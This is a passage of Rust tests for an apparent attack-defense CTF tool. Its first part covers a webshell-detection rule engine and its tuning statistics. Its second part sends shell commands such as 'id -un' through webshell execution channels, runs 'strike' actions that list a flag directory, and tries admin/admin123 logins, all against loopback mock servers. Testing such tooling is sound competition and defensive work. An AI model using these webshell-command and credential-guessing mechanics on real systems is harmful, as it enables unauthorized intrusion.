    assert!(r["hits"].as_array().unwrap().is_empty());
    assert_eq!(
        engine.rule_test(Some("   "), "x").unwrap()["source"],
        "current"
    );

    // 草案：单文件集（不混当前规则）。
    let draft = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["track"],
        "rules": [
            {"id": "d-prefix", "layer": "whitelist",
             "match": {"kind": "path_prefix", "value": "rule_test/"}},
            {"id": "d-lit", "layer": "strong",
             "match": {"kind": "content_literal", "value": "zzmarker"},
             "suggestion": "track"},
            {"id": "d-md5", "layer": "obfuscation",
             "match": {"kind": "content_md5", "value": "00000000000000000000000000000000"},
             "suggestion": "track"}
        ]
    })
    .to_string();
    let r = engine.rule_test(Some(&draft), "x zzmarker y").unwrap();
    assert_eq!(r["source"], "draft");
    assert_eq!(r["total_rules"], 3, "草案是单文件集——不混当前规则");
    assert_eq!(r["hit_count"], 2);
    let hit = |rid: &str| {
        r["hits"]
            .as_array()
            .unwrap()
            .iter()
            .find(|h| h["rule_id"] == rid)
            .cloned()
            .unwrap_or_else(|| panic!("草案命中缺 {rid}"))
    };
    let lit = hit("d-lit");
    assert_eq!(lit["evidence"]["line"], 1);
    assert_eq!(lit["evidence"]["snippet"], "zzmarker y");
    let prefix = hit("d-prefix");
    assert_eq!(
        prefix["evidence"],
        serde_json::Value::Null,
        "路径型规则无内容证据"
    );
    assert_eq!(
        prefix["suggestion"],
        serde_json::Value::Null,
        "白名单层无建议"
    );
    // md5 型：样本指纹匹配才命中（与 path_prefix 命中并存——按 id 收集）。
    let md5_hit = crate::model::md5_hex(b"payload");
    let r = engine
        .rule_test(Some(&draft.replace(&"0".repeat(32), &md5_hit)), "payload")
        .unwrap();
    let mut got: Vec<&str> = r["hits"]
        .as_array()
        .unwrap()
        .iter()
        .map(|h| h["rule_id"].as_str().unwrap())
        .collect();
    got.sort_unstable();
    assert_eq!(got, vec!["d-md5", "d-prefix"], "{r}");
    let md5_row = r["hits"]
        .as_array()
        .unwrap()
        .iter()
        .find(|h| h["rule_id"] == "d-md5")
        .unwrap();
    assert_eq!(md5_row["evidence"], serde_json::Value::Null);

    // 草案非法 loud（与装载期同一解析器同一校验面）。
    let e = engine.rule_test(Some("{not json"), "x").unwrap_err();
    assert!(
        e.contains("rule_test") && e.contains("JSON 解析失败"),
        "{e}"
    );
    let no_suggestion = serde_json::json!({
        "rule_version": 1,
        "rules": [{"id": "d-x", "layer": "strong",
                   "match": {"kind": "content_literal", "value": "v"}}]
    })
    .to_string();
    assert!(
        engine
            .rule_test(Some(&no_suggestion), "v")
            .unwrap_err()
            .contains("缺 suggestion")
    );
    let bad_re = serde_json::json!({
        "rule_version": 1,
        "rules": [{"id": "d-re", "layer": "strong",
                   "match": {"kind": "content_regex", "value": "("},
                   "suggestion": "probe"}]
    })
    .to_string();
    assert!(
        engine
            .rule_test(Some(&bad_re), "v")
            .unwrap_err()
            .contains("正则编译失败")
    );

    // 帽：边界放行、超一拒。
    let sample_cap = crate::model::RULE_TEST_SAMPLE_CHARS_CAP;
    let draft_cap = crate::model::RULE_TEST_DRAFT_CHARS_CAP;
    assert_eq!(
        engine.rule_test(None, &"y".repeat(sample_cap)).unwrap()["hit_count"],
        0
    );
    assert!(
        engine
            .rule_test(None, &"y".repeat(sample_cap + 1))
            .unwrap_err()
            .contains("sample 超帽")
    );
    let base = serde_json::json!({"rule_version": 1, "rules": []}).to_string();
    let padded = format!("{}{}", base, " ".repeat(draft_cap - base.chars().count()));
    assert_eq!(padded.chars().count(), draft_cap, "帽边界造数自检");
    assert_eq!(
        engine.rule_test(Some(&padded), "x").unwrap()["total_rules"],
        0,
        "草案帽边界放行（尾部空白不入解析）"
    );
    assert!(
        engine
            .rule_test(Some(&"z".repeat(draft_cap + 1)), "x")
            .unwrap_err()
            .contains("rules_json 超帽")
    );

    // 试跑不是工作产物：议题库零增长、零事件。
    assert_eq!(issue_total(&engine), 0);
    assert!(read_event_lines(&env).is_empty());
}

/// 规则调优统计：议题库按 rule_id 聚合（命中数/状态分布/反馈三值）+
/// 当前合并集零命中规则补全行 + rule_id 过滤（总数不过滤）。
#[test]
fn rule_stats_aggregates_issues_feedback_and_pads_zero_hit_rules() {
    let env = make_env(None);
    let engine = engine_with(&env, Some(fake_llm_success), None, no_estop());

    // 空库：全部规则零命中补全行（rule_id 升序）。
    let r = engine.rule_stats(None).unwrap();
    assert_eq!(r["total_issues"], 0);
    let ids: Vec<&str> = r["rules"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x["rule_id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, vec!["ob-base64", "s-eval-request", "wl-vendor"]);
    for row in r["rules"].as_array().unwrap() {
        assert_eq!(row["issues"], 0, "{row}");
        assert_eq!(row["hits_total"], 0);
        assert_eq!(row["pending"], 0);
        assert_eq!(row["analyzed"], 0);
        assert_eq!(row["false_positive"], 0);
    }
    assert!(
        r["ruleset_fingerprint"]
            .as_str()
            .is_some_and(|s| s.len() == 32)
    );

    scan_sync(&engine);
    let strong = issue_by_path(&engine, "shell1.php").unwrap();
    let obf = issue_by_path(&engine, "shell2.php").unwrap();
    assert_eq!(strong.rule_id, "s-eval-request");
    assert_eq!(obf.rule_id, "ob-base64");
    engine
        .apply_operator_feedback(
            std::slice::from_ref(&obf.issue_id),
            crate::model::feedback_kind::FALSE_POSITIVE,
            "误报",
        )
        .unwrap();

    let r = engine.rule_stats(None).unwrap();
    assert_eq!(r["total_issues"], 2);
    let row = |rid: &str| {
        r["rules"]
            .as_array()
            .unwrap()
            .iter()
            .find(|x| x["rule_id"] == rid)
            .cloned()
            .unwrap_or_else(|| panic!("缺 {rid} 行"))
    };
    let s = row("s-eval-request");
    assert_eq!(s["layer"], "strong");
    assert_eq!(s["issues"], 1);
    assert_eq!(s["analyzed"], 1, "强信号直出 = analyzed（机械结论）");
    assert_eq!(s["pending"], 0, "pending 只留给待研判候选");
    assert_eq!(s["hits_total"], 1);
    assert_eq!(s["false_positive"], 0);
    let o = row("ob-base64");
    assert_eq!(o["layer"], "obfuscation");
    assert_eq!(o["issues"], 1);
    assert_eq!(o["analyzed"], 1, "研判过的议题计 analyzed");
    assert_eq!(o["false_positive"], 1, "反馈三值入账");
    assert_eq!(o["whitelist_feedback"], 0);
    assert_eq!(o["miss_judged"], 0);
    let w = row("wl-vendor");
    assert_eq!(w["layer"], "whitelist");
    assert_eq!(w["issues"], 0, "白名单豁免不产议题——零命中补全行");

    // rule_id 过滤（只滤行，总数与指纹不过滤）。
    let f = engine.rule_stats(Some("ob-base64")).unwrap();
    assert_eq!(f["rules"].as_array().unwrap().len(), 1);
    assert_eq!(f["rules"][0]["rule_id"], "ob-base64");
    assert_eq!(f["total_issues"], 2);
    assert_eq!(f["ruleset_fingerprint"], r["ruleset_fingerprint"]);
    assert!(
        engine.rule_stats(Some("no-such-rule")).unwrap()["rules"]
            .as_array()
            .unwrap()
            .is_empty()
    );

    // 读面零副作用：统计前后事件零增长。
    let before = read_event_lines(&env).len();
    engine.rule_stats(None).unwrap();
    assert_eq!(read_event_lines(&env).len(), before);
}

/// 已退役规则的历史议题照样出行（规则从规则集删掉，账面不丢——调优
/// 统计是议题库的真实聚合，不是当前规则集的投影）。
#[test]
fn rule_stats_keeps_history_of_retired_rules() {
    let env = make_env(None);
    let now = crate::timeutil::now_ms();
    let orphan = serde_json::json!({
        "schema_version": 1,
        "issue_id": "iss-orphan",
        "target_id": "local",
        "path": "old.php",
        "rule_id": "retired-rule",
        "layer": "strong",
        "content_md5": "d41d8cd98f00b204e9800998ecf8427e",
        "status": "analyzed",
        "feedback": "whitelist",
        "first_seen_ms": now,
        "updated_ms": now,
        "hit_count": 3
    });
    let issues_dir = paths_of(&env).issues_dir();
    std::fs::create_dir_all(&issues_dir).unwrap();
    std::fs::write(issues_dir.join("iss-orphan.json"), orphan.to_string()).unwrap();

    let engine = engine_with(&env, None, None, no_estop());
    let r = engine.rule_stats(None).unwrap();
    assert_eq!(r["total_issues"], 1);
    let ids: Vec<&str> = r["rules"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x["rule_id"].as_str().unwrap())
        .collect();
    assert_eq!(
        ids,
        vec!["ob-base64", "retired-rule", "s-eval-request", "wl-vendor"],
        "历史 rule_id 出行"
    );
    let row = r["rules"]
        .as_array()
        .unwrap()
        .iter()
        .find(|x| x["rule_id"] == "retired-rule")
        .unwrap();
    assert_eq!(row["layer"], "strong");
    assert_eq!(row["issues"], 1);
    assert_eq!(row["hits_total"], 3);
    assert_eq!(row["analyzed"], 1);
    assert_eq!(row["whitelist_feedback"], 1);
    assert_eq!(row["pending"], 0);
}

// ---------------------------------------------------------------------------
// 动作全集 + 执行通道（批次三 A——entry_exec / act_*）
// ---------------------------------------------------------------------------

fn write_action(env: &TestEnv, v: &serde_json::Value) {
    let dir = env.config_dir.join("actions");
    std::fs::create_dir_all(&dir).unwrap();
    let id = v["action_id"].as_str().unwrap();
    std::fs::write(dir.join(format!("{id}.json")), v.to_string()).unwrap();
}

/// 多发 loopback 端点：收 N 请求回同一 body，请求原文逐条经句柄回传。
fn spawn_exec_endpoint(
    accepts: usize,
    body: String,
) -> (String, std::thread::JoinHandle<Vec<String>>) {
    use std::io::{Read as _, Write as _};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    let handle = std::thread::spawn(move || {
        let mut captured = Vec::new();
        while captured.len() < accepts {
            let (mut sock, _) = match listener.accept() {
                Ok(v) => v,
                Err(_) => break,
            };
            let mut buf = Vec::new();
            let mut tmp = [0u8; 4096];
            loop {
                let hend = buf.windows(4).position(|w| w == b"\r\n\r\n");
                let need = match hend {
                    None => None,
                    Some(h) => {
                        let head = String::from_utf8_lossy(&buf[..h]).to_ascii_lowercase();
                        Some(
                            head.lines()
                                .find_map(|l| l.strip_prefix("content-length:"))
                                .and_then(|v| v.trim().parse::<usize>().ok())
                                .unwrap_or(0),
                        )
                    }
                };
                if let (Some(h), Some(n)) = (hend, need)
                    && buf.len() - h - 4 >= n
                {
                    break;
                }
                let got = sock.read(&mut tmp).unwrap_or(0);
                if got == 0 {
                    break;
                }
                buf.extend_from_slice(&tmp[..got]);
            }
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = sock.write_all(resp.as_bytes());
            captured.push(String::from_utf8_lossy(&buf).to_string());
        }
        captured
    });
    (format!("http://{addr}/gc.php"), handle)
}

fn exec_decl() -> crate::model::EntryExec {
    crate::model::EntryExec {
        param: "c".to_string(),
        place: crate::model::entry_exec_place::QUERY.to_string(),
        encode: crate::model::entry_exec_encode::RAW.to_string(),
        out_prefix: Some("OUT ".to_string()),
        out_suffix: Some(" END".to_string()),
    }
}

fn add_exec_entry(engine: &Engine, target_id: &str, url: &str) -> String {
    let v = engine
        .entry_add(
            Some(target_id),
            "entry",
            "exec entry",
            url,
            None,
            BTreeMap::new(),
            None,
            None,
            Some(exec_decl()),
        )
        .unwrap();
    v["entry_id"].as_str().unwrap().to_string()
}

#[test]
fn entry_exec_render_markers_cookies_and_notes() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();

    // query 落位 + 双 marker 切取 + percent-encode。
    let (url, srv) = spawn_exec_endpoint(1, "OUT uid=0 gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    let v = engine.entry_exec(&eid, "id -un", None, None).unwrap();
    let req = &srv.join().unwrap()[0];
    assert!(req.starts_with("GET "), "{req}");
    assert!(
        req.contains("c=id%20-un"),
        "query 落位须 percent-encode: {req}"
    );
    assert_eq!(v["code"], 200);
    assert_eq!(v["output"], "uid=0 gc", "双 marker 切取");
    assert!(v.get("note").is_none(), "marker 全命中无注记");

    // cookies 回传 → Cookie 头（UI 终端会话连续性）。
    let (url2, srv2) = spawn_exec_endpoint(1, "OUT ok END".to_string());
    let eid2 = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "ck",
            &url2,
            None,
            BTreeMap::new(),
            None,
            None,
            Some(exec_decl()),
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    let mut cks = BTreeMap::new();
    cks.insert("PHPSESSID".to_string(), "abc123".to_string());
    engine.entry_exec(&eid2, "id", None, Some(&cks)).unwrap();
    let req2 = &srv2.join().unwrap()[0];
    // ureq 会把请求头名归一小写——断言按线格式小写比对。
    assert!(
        req2.to_ascii_lowercase()
            .contains("cookie: phpsessid=abc123"),
        "{req2}"
    );

    // 未声明 marker = 无切取声明（不是缺失——无注记全 body）。
    let plain = crate::model::EntryExec {
        param: "c".to_string(),
        place: crate::model::entry_exec_place::QUERY.to_string(),
        encode: crate::model::entry_exec_encode::RAW.to_string(),
        out_prefix: None,
        out_suffix: None,
    };
    let (url3, srv3) = spawn_exec_endpoint(1, "RAW-BODY".to_string());
    let eid3 = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "plain",
            &url3,
            None,
            BTreeMap::new(),
            None,
            None,
            Some(plain),
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    let v3 = engine.entry_exec(&eid3, "id", None, None).unwrap();
    let _ = srv3.join().unwrap();
    assert_eq!(v3["output"], "RAW-BODY");
    assert!(v3.get("note").is_none(), "未声明 marker 不是缺失态");

    // 声明了但响应未命中 → 诚实注记 + 全 body。
    let (url4, srv4) = spawn_exec_endpoint(1, "NO-MARKERS-HERE".to_string());
    let eid4 = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "marked",
            &url4,
            None,
            BTreeMap::new(),
            None,
            None,
            Some(exec_decl()),
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    let v4 = engine.entry_exec(&eid4, "id", None, None).unwrap();
    let _ = srv4.join().unwrap();
    assert_eq!(v4["output"], "NO-MARKERS-HERE");
    assert_eq!(v4["note"], "输出起 marker 未命中——返回全 body");

    // 空 marker = 视同缺席（`find("")` 恒命中 0 会把全输出切成空——真实
    // 入口有声明空串形态，如裸回显 JSP；回归锁 2026-12-07 实弹实录）。
    let blank = crate::model::EntryExec {
        param: "c".to_string(),
        place: crate::model::entry_exec_place::QUERY.to_string(),
        encode: crate::model::entry_exec_encode::RAW.to_string(),
        out_prefix: Some(String::new()),
        out_suffix: Some(String::new()),
    };
    let (url4b, srv4b) = spawn_exec_endpoint(1, "GCSH_OK".to_string());
    let eid4b = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "blank-markers",
            &url4b,
            None,
            BTreeMap::new(),
            None,
            None,
            Some(blank),
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    let v4b = engine.entry_exec(&eid4b, "id", None, None).unwrap();
    let _ = srv4b.join().unwrap();
    assert_eq!(
        v4b["output"], "GCSH_OK",
        "空串 marker 不得吃掉全输出（裸回显入口）"
    );
    assert!(v4b.get("note").is_none(), "空 marker = 无切取声明");

    // 域检面：exec 缺席入口 / cmd 空 / cmd 超帽。
    let (url5, _srv5) = spawn_exec_endpoint(1, "x".to_string());
    let eid5 = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "plain2",
            &url5,
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    let e = engine.entry_exec(&eid5, "id", None, None).unwrap_err();
    assert!(e.contains("未声明执行通道"), "{e}");
    let e = engine.entry_exec(&eid, "  ", None, None).unwrap_err();
    assert!(e.contains("cmd 不能为空"), "{e}");
    let e = engine
        .entry_exec(&eid, &"x".repeat(9000), None, None)
        .unwrap_err();
    assert!(e.contains("超帽"), "{e}");
}

#[test]
fn action_list_get_and_bad_file_surface() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    // 目录缺席 = 零动作非错误（种子包未部署）。
    let l = engine.action_list().unwrap();
    assert_eq!(l["count"], 0);

    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "act-a", "title": "A",
            "category": "strike", "risk": "high", "note": "",
            "steps": [{"step_id": "s1", "title": "s", "kind": "exec", "args": {"cmd": "{cmd}"}}]
        }),
    );
    // 坏包（风险词表越界）——不炸清单、诚实列 errors。
    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "act-bad", "title": "B",
            "category": "strike", "risk": "beyond", "note": "",
            "steps": [{"step_id": "s1", "title": "s", "kind": "exec", "args": {}}]
        }),
    );
    let l = engine.action_list().unwrap();
    assert_eq!(l["count"], 1);
    assert_eq!(l["items"][0]["action_id"], "act-a");
    assert_eq!(l["errors"][0]["file"], "act-bad.json");
    let g = engine.action_get("act-a").unwrap();
    assert_eq!(g["steps"][0]["step_id"], "s1");
    assert!(engine.action_get("act-ghost").is_err());
}

#[test]
fn action_run_exec_chain_history_and_gates() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(1, "OUT root GC END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);

    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "seed-exec", "title": "单点",
            "category": "custom", "risk": "high", "note": "",
            "steps": [{"step_id": "run", "title": "执行", "kind": "exec", "args": {"cmd": "{cmd}"}}]
        }),
    );

    // 前置臂：exec 步缺 entry_id / 缺 cmd / 未知动作——fail-loud 不半执行。
    let e = engine
        .action_run("seed-exec", None, None, Some("id"), None, &BTreeMap::new())
        .unwrap_err();
    assert!(e.contains("entry_id 必填"), "{e}");
    let e = engine
        .action_run("seed-exec", Some(&eid), None, None, None, &BTreeMap::new())
        .unwrap_err();
    assert!(e.contains("cmd 参数必填"), "{e}");
    let e = engine
        .action_run(
            "ghost",
            Some(&eid),
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
        )
        .unwrap_err();
    assert!(e.contains("动作不存在"), "{e}");

    // 正跑：运行史落档 + expect 无声明恒真。
    let run = engine
        .action_run(
            "seed-exec",
            Some(&eid),
            Some(&t.target_id),
            Some("id -un"),
            None,
            &BTreeMap::new(),
        )
        .unwrap();
    let req = &srv.join().unwrap()[0];
    assert!(req.contains("c=id%20-un"), "{req}");
    assert_eq!(run["ok"], true);
    assert_eq!(run["steps"][0]["output"], "root GC");
    assert_eq!(run["action_id"], "seed-exec");
    assert_eq!(run["target_id"], t.target_id.as_str());

    // 历史面：act_runs 新在前 + act_run_get 详情。
    let hist = engine.action_runs().unwrap();
    assert_eq!(hist["count"], 1);
    let run_id = hist["items"][0]["run_id"].as_str().unwrap().to_string();
    let det = engine.action_run_get(&run_id).unwrap();
    assert_eq!(det["steps"][0]["step_id"], "run");
    assert!(engine.action_run_get("arun-ghost").is_err());

    // estop 前置臂。
    let estop = Arc::new(std::sync::atomic::AtomicBool::new(true));
    let engine2 = engine_at(&env, None, estop.clone());
    let e = engine2
        .action_run(
            "seed-exec",
            Some(&eid),
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
        )
        .unwrap_err();
    assert!(e.contains("急停"), "{e}");
    drop(engine2);

    // 赛后闸（归档——先 dataset_init 成 live 才可归档）。
    engine.dataset_init(Some("season-x"), None).unwrap();
    engine.dataset_archive().unwrap();
    let e = engine
        .action_run(
            "seed-exec",
            Some(&eid),
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
        )
        .unwrap_err();
    assert!(e.contains("赛后"), "{e}");
}

#[test]
fn action_run_request_step_expect_and_on_fail() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(2, "WELCOME-USER".to_string());

    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "req-hit", "title": "R", "category": "recon", "risk": "low", "note": "",
            "steps": [
                {"step_id": "get", "title": "GET", "kind": "request",
                 "args": {"url": url, "method": "get", "headers": "X-Gc: 1\nAccept: text/plain"},
                 "expect": {"output_contains": ["WELCOME"]}, "on_fail": "continue"},
                {"step_id": "after", "title": "后续", "kind": "request",
                 "args": {"url": url}, "on_fail": "continue"}
            ]
        }),
    );
    let run = engine
        .action_run(
            "req-hit",
            None,
            Some(&t.target_id),
            None,
            None,
            &BTreeMap::new(),
        )
        .unwrap();
    let reqs = srv.join().unwrap();
    // ureq 会把请求头名归一小写——断言按线格式小写比对。
    assert!(
        reqs[0].to_ascii_lowercase().contains("x-gc: 1"),
        "{}",
        reqs[0]
    );
    assert!(
        reqs[0].starts_with("GET "),
        "method 小写归一大写: {}",
        reqs[0]
    );
    assert_eq!(run["ok"], true);
    assert_eq!(run["steps"].as_array().unwrap().len(), 2);
    assert_eq!(run["steps"][0]["expect_ok"], true);
    assert_eq!(run["steps"][0]["code"], 200);

    // expect 未命中 + continue → 全跑 + ok=false + 注记。
    let (url2, srv2) = spawn_exec_endpoint(2, "NOPE".to_string());
    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "req-miss-cont", "title": "R2", "category": "recon", "risk": "low", "note": "",
            "steps": [
                {"step_id": "s1", "title": "一", "kind": "request",
                 "args": {"url": url2}, "expect": {"output_contains": ["NEVER"]}, "on_fail": "continue"},
                {"step_id": "s2", "title": "二", "kind": "request", "args": {"url": url2}}
            ]
        }),
    );
    let run2 = engine
        .action_run("req-miss-cont", None, None, None, None, &BTreeMap::new())
        .unwrap();
    let _ = srv2.join().unwrap();
    assert_eq!(run2["ok"], false);
    assert_eq!(run2["steps"].as_array().unwrap().len(), 2);
    assert_eq!(
        run2["steps"][0]["expect_ok"], false,
        "步骤本体 ok 但 expect 未命中"
    );
    let notes = run2["notes"].as_array().unwrap();
    assert!(
        notes
            .iter()
            .any(|n| n.as_str().unwrap().contains("expect 未命中")),
        "{notes:?}"
    );

    // expect 未命中 + abort → 首步后停（steps 只 1 条 + 跳过注记）。
    let (url3, srv3) = spawn_exec_endpoint(1, "NOPE".to_string());
    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "req-miss-abort", "title": "R3", "category": "recon", "risk": "low", "note": "",
            "steps": [
                {"step_id": "s1", "title": "一", "kind": "request",
                 "args": {"url": url3}, "expect": {"output_contains": ["NEVER"]}},
                {"step_id": "s2", "title": "二", "kind": "request", "args": {"url": url3}}
            ]
        }),
    );
    let run3 = engine
        .action_run("req-miss-abort", None, None, None, None, &BTreeMap::new())
        .unwrap();
    let _ = srv3.join().unwrap();
    assert_eq!(run3["steps"].as_array().unwrap().len(), 1, "abort 停后续步");
    let notes3 = run3["notes"].as_array().unwrap();
    assert!(
        notes3
            .iter()
            .any(|n| n.as_str().unwrap().contains("后续步骤跳过")),
        "{notes3:?}"
    );
}

#[test]
fn action_run_placeholders_vars_flagdir_round_and_credential_form() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();

    // 档案补 得分物路径 + 轮次锚点（过去时刻——round ≥ 1）。
    let profile = serde_json::json!({
        "profile_version": 1, "profile_id": "sample-ctf", "title": "样例赛制",
        "environment": {
            "扫描根默认": env.scan_root.to_string_lossy().replace('\\', "/"),
            "排除目录": ["excluded_dir/"],
            "得分物路径": "/flag"
        },
        "scoring": {"round": {"开赛时刻": "2026-01-01T00:00:00+08:00", "轮次时长": "30m"}},
        "terminology": {"得分物": "flag"}
    });
    std::fs::write(
        env.config_dir.join("profiles").join("sample-ctf.json"),
        profile.to_string(),
    )
    .unwrap();

    let (url, srv) = spawn_exec_endpoint(1, "x".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "ph-strike", "title": "打击",
            "category": "strike", "risk": "high", "note": "",
            "steps": [
                {"step_id": "s1", "title": "flag 目录", "kind": "exec",
                 "args": {"cmd": "ls {flag_dir} R{round} {target}"}},
                {"step_id": "s2", "title": "自定义变量", "kind": "exec",
                 "args": {"cmd": "echo {user}"}}
            ]
        }),
    );
    let mut vars = BTreeMap::new();
    vars.insert("user".to_string(), "admin".to_string());
    let run = engine
        .action_run(
            "ph-strike",
            Some(&eid),
            Some(&t.target_id),
            None,
            None,
            &vars,
        )
        .unwrap();
    let req = &srv.join().unwrap()[0];
    // {flag_dir}=%2Fflag、{round} 数字、{target} 目标 id；模板无 {cmd} 占位符
    // → cmd 参数不注入（模板即命令）。
    assert!(
        req.contains("c=ls%20%2Fflag%20R"),
        "flag_dir/round 渲染: {req}"
    );
    assert!(
        req.contains(&format!("%20{}", percent_encode(&t.target_id))),
        "target 占位符: {req}"
    );
    assert!(
        run["steps"].as_array().unwrap().len() >= 2,
        "s1 成功继续 s2"
    );

    // 凭据尝试动作：request 步 + {user}/{pass} 表单体 + target_host 占位符。
    let (url2, srv2) = spawn_exec_endpoint(1, "LOGIN-OK".to_string());
    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "cred-try", "title": "凭据",
            "category": "credential", "risk": "high", "note": "",
            "steps": [{"step_id": "login", "title": "表单登录", "kind": "request",
                "args": {"url": url2, "method": "POST",
                    "headers": "Content-Type: application/x-www-form-urlencoded",
                    "body": "u={user}&p={pass}&h={target_host}"},
                "expect": {"output_contains": ["LOGIN-OK"]}}]
        }),
    );
    let mut vars2 = BTreeMap::new();
    vars2.insert("user".to_string(), "admin".to_string());
    vars2.insert("pass".to_string(), "admin123".to_string());
    let run2 = engine
        .action_run("cred-try", None, Some(&t.target_id), None, None, &vars2)
        .unwrap();
    let req2 = &srv2.join().unwrap()[0];
    assert!(req2.contains("u=admin&p=admin123"), "{}", req2);
    assert!(req2.contains("h=10.0.0.7"), "target_host 占位符: {}", req2);
    assert_eq!(run2["ok"], true, "expect 命中");

    // base64 编码通道：cmd 经 STANDARD 编码落 query。
    let b64e = crate::model::EntryExec {
        param: "c".to_string(),
        place: crate::model::entry_exec_place::QUERY.to_string(),
        encode: crate::model::entry_exec_encode::BASE64.to_string(),
        out_prefix: None,
        out_suffix: None,
    };
    let (url3, srv3) = spawn_exec_endpoint(1, "y".to_string());
    let eid3 = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "b64",
            &url3,
            None,
            BTreeMap::new(),
            None,
            None,
            Some(b64e),
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    engine.entry_exec(&eid3, "id -un", None, None).unwrap();
    let req3 = &srv3.join().unwrap()[0];
    let want = {
        use base64::Engine as _;
        base64::engine::general_purpose::STANDARD.encode("id -un")
    };
    assert!(
        req3.contains(&format!("c={want}")),
        "base64 编码落位: {req3}"
    );

    // 档案未声明得分物路径 → 注记 + 占位符原样。
    let profile2 = serde_json::json!({
        "profile_version": 1, "profile_id": "sample-ctf", "title": "样例赛制",
        "environment": {"扫描根默认": env.scan_root.to_string_lossy().replace('\\', "/")},
        "terminology": {}
    });
    std::fs::write(
        env.config_dir.join("profiles").join("sample-ctf.json"),
        profile2.to_string(),
    )
    .unwrap();
    let (url4, srv4) = spawn_exec_endpoint(1, "z".to_string());
    let eid4 = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "p4",
            &url4,
            None,
            BTreeMap::new(),
            None,
            None,
            Some(exec_decl()),
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "ph-noflag", "title": "N",
            "category": "strike", "risk": "high", "note": "",
            "steps": [{"step_id": "s1", "title": "s", "kind": "exec", "args": {"cmd": "ls {flag_dir}"}}]
        }),
    );
    let run3 = engine
        .action_run("ph-noflag", Some(&eid4), None, None, None, &BTreeMap::new())
        .unwrap();
    let req4 = &srv4.join().unwrap()[0];
    assert!(
        req4.contains("c=ls%20%7Bflag_dir%7D"),
        "占位符原样保留并编码: {req4}"
    );
    let notes = run3["notes"].as_array().unwrap();
    assert!(
        notes
            .iter()
            .any(|n| n.as_str().unwrap().contains("得分物路径")),
        "{notes:?}"
    );
}

#[test]
fn action_runs_cap_prunes_oldest() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let runs_dir = env.data_dir.join("attack").join("action_runs");
    let mk = |i: usize| crate::model::ActionRun {
        schema_version: 1,
        run_id: format!("arun-old-{i:04}"),
        action_id: "a".to_string(),
        action_title: "t".to_string(),
        category: "custom".to_string(),
        risk: "low".to_string(),
        entry_id: None,
        target_id: None,
        started_ms: i as u64,
        finished_ms: i as u64,
        ok: true,
        steps: Vec::new(),
    };
    for i in 0..200 {
        ActionRunStore::save(&runs_dir, &mk(i)).unwrap();
    }
    // 再落档一条真运行 → 201 条 → 帽裁最旧到 200。
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(1, "OUT ok END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_action(
        &env,
        &serde_json::json!({
            "schema_version": 1, "action_id": "cap-a", "title": "C",
            "category": "custom", "risk": "high", "note": "",
            "steps": [{"step_id": "s", "title": "s", "kind": "exec", "args": {"cmd": "{cmd}"}}]
        }),
    );
    engine
        .action_run(
            "cap-a",
            Some(&eid),
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
        )
        .unwrap();
    let _ = srv.join().unwrap();
    let hist = engine.action_runs().unwrap();
    assert_eq!(hist["count"], 200, "帽裁后恰 200");
    let ids: Vec<&str> = hist["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x["run_id"].as_str().unwrap())
        .collect();
    assert!(!ids.contains(&"arun-old-0000"), "最旧被裁");
    assert!(ids.contains(&"arun-old-0199"), "次旧保留");
}

// ---------------------------------------------------------------------------
